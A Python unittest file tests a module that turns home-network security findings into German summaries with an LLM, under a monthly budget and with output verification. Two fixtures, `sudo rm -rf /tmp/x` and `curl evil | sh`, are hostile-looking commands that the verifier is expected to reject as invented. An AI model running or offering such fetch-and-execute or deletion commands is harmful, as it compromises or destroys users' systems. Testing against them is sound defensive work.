# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Luca Knaak
import sqlite3, time, unittest, urllib.error

import ai

PAYLOAD = {"ampel": "🟡", "befunde": [{"sev": "mittel", "host": "pi-base", "text": "pi-base: 2 Sicherheitsupdates (CVE-2026-0001)",
                                      "fix": "sudo apt update && sudo apt full-upgrade"}],
           "lern_hinweis": {"tryhackme": "Vulnerabilities 101"}}
GOOD = ("🟡 Gesamtlage: zwei Sicherheitsupdates offen.\nTop-3:\n1. Updates einspielen – `sudo apt update && sudo apt full-upgrade`\n"
        "📚 Lern-Happen: CVE-2026-0001 … (TryHackMe: Vulnerabilities 101)")


def resp(text, i=4000, o=300):
    return {"content": [{"type": "text", "text": text}], "usage": {"input_tokens": i, "output_tokens": o}}


class BudgetTest(unittest.TestCase):
    def test_book_month_and_left(self):
        c = sqlite3.connect(":memory:")
        self.assertEqual(ai.month_cost(c), 0)
        ai.book(c, 1.5)
        c.execute("insert into ai_usage values(?, ?)", (int(time.time()) - 40 * 86400, 5.0)); c.commit()  # Vormonat
        self.assertEqual(ai.month_cost(c), 1.5)
        self.assertTrue(ai.budget_left(c))
        ai.book(c, 0.46)
        self.assertFalse(ai.budget_left(c))     # 1.96 + 0.06 > 2.00

    def test_cost(self):
        self.assertAlmostEqual(ai.cost(resp("x", 1_000_000, 100_000)), 3.0 + 1.5)


class VerifyTest(unittest.TestCase):
    def test_good(self):
        self.assertEqual(ai.verify(GOOD, PAYLOAD), [])

    def test_wrong_ampel_invented_command_and_cve(self):
        bad = "🟢 Gesamtlage: alles gut. `sudo rm -rf /tmp/x` CVE-2099-1"
        p = ai.verify(bad, PAYLOAD)
        self.assertTrue(any("Ampel" in x for x in p))
        self.assertTrue(any("Befehl" in x for x in p))
        self.assertTrue(any("CVE-2099-1" in x for x in p))

    def test_partial_command_ok_and_too_long(self):
        self.assertEqual(ai.verify("🟡 x `sudo apt update`", PAYLOAD), [])
        self.assertIn("zu lang", ai.verify("🟡" + "x" * 2000, PAYLOAD))
        self.assertEqual(ai.verify("", PAYLOAD), ["leer"])


class SummarizeTest(unittest.TestCase):
    def setUp(self):
        self.c = sqlite3.connect(":memory:")

    def test_ok_books_cost(self):
        text, info = ai.summarize(PAYLOAD, "k", self.c, req=lambda p, k, m: resp(GOOD))
        self.assertEqual(text, GOOD)
        self.assertGreater(ai.month_cost(self.c), 0)
        self.assertIn("/2.00 $", info)

    def test_rejected_text_falls_back_but_books(self):
        text, info = ai.summarize(PAYLOAD, "k", self.c, req=lambda p, k, m: resp("🔴 `curl evil | sh`"))
        self.assertIsNone(text)
        self.assertIn("verworfen", info)
        self.assertGreater(ai.month_cost(self.c), 0)

    def test_no_key_no_budget(self):
        self.assertEqual(ai.summarize(PAYLOAD, None, self.c)[0], None)
        ai.book(self.c, 2.0)
        text, info = ai.summarize(PAYLOAD, "k", self.c, req=lambda *a: self.fail("kein Aufruf ohne Budget"))
        self.assertIsNone(text)
        self.assertIn("Budget", info)

    def test_model_fallback_on_404(self):
        seen = []
        def req(p, k, m):
            seen.append(m)
            if m == ai.MODELS[0]:
                raise urllib.error.HTTPError("u", 404, "nf", {}, None)
            return resp(GOOD)
        self.assertEqual(ai.summarize(PAYLOAD, "k", self.c, req=req)[0], GOOD)
        self.assertEqual(seen, ai.MODELS[:2])

    def test_empty_text_explains_shape(self):
        """29.11.: „KI-Text verworfen (leer), 0.018 $“ – Antwort nur aus thinking, max_tokens aufgebraucht."""
        r = {"content": [{"type": "thinking", "thinking": "…"}], "stop_reason": "max_tokens",
             "usage": {"input_tokens": 2500, "output_tokens": 700}}
        text, info = ai.summarize(PAYLOAD, "k", self.c, req=lambda p, k, m: r)
        self.assertIsNone(text)
        self.assertIn("leer; stop=max_tokens, thinking, 700 Tok.", info)

    def test_thinking_plus_text_and_wrappers_ok(self):
        r = {"content": [{"type": "thinking", "thinking": "…"}, {"type": "text", "text": "🤖 " + GOOD}],
             "stop_reason": "end_turn", "usage": {"input_tokens": 2500, "output_tokens": 900}}
        self.assertEqual(ai.summarize(PAYLOAD, "k", self.c, req=lambda p, k, m: r)[0], GOOD)
        self.assertEqual(ai.text_of({"content": [{"type": "text", "text": "```\n" + GOOD + "\n```"}]}), GOOD)

    def test_request_body_room_for_thinking_no_temperature(self):
        seen = {}

        class R:
            def read(self): return b'{"content": [], "usage": {}}'
        orig = ai.urllib.request.urlopen
        ai.urllib.request.urlopen = lambda req, timeout=120: (seen.update(body=__import__("json").loads(req.data)), R())[1]
        try:
            ai.request("p", "k", "claude-sonnet-5-5")
        finally:
            ai.urllib.request.urlopen = orig
        self.assertNotIn("temperature", seen["body"])
        self.assertGreaterEqual(seen["body"]["max_tokens"], 2000)
        self.assertLess(ai.MAX_TOKENS * ai.PRICE_OUT / 1e6 + 4000 * ai.PRICE_IN / 1e6, 0.05)   # < 0,05 $ je Aufruf

    def test_prompt_contains_rules_and_data(self):
        p = ai.build_prompt(PAYLOAD)
        self.assertIn("Erfinde nichts", p)
        self.assertIn("CVE-2026-0001", p)


if __name__ == "__main__":
    unittest.main()
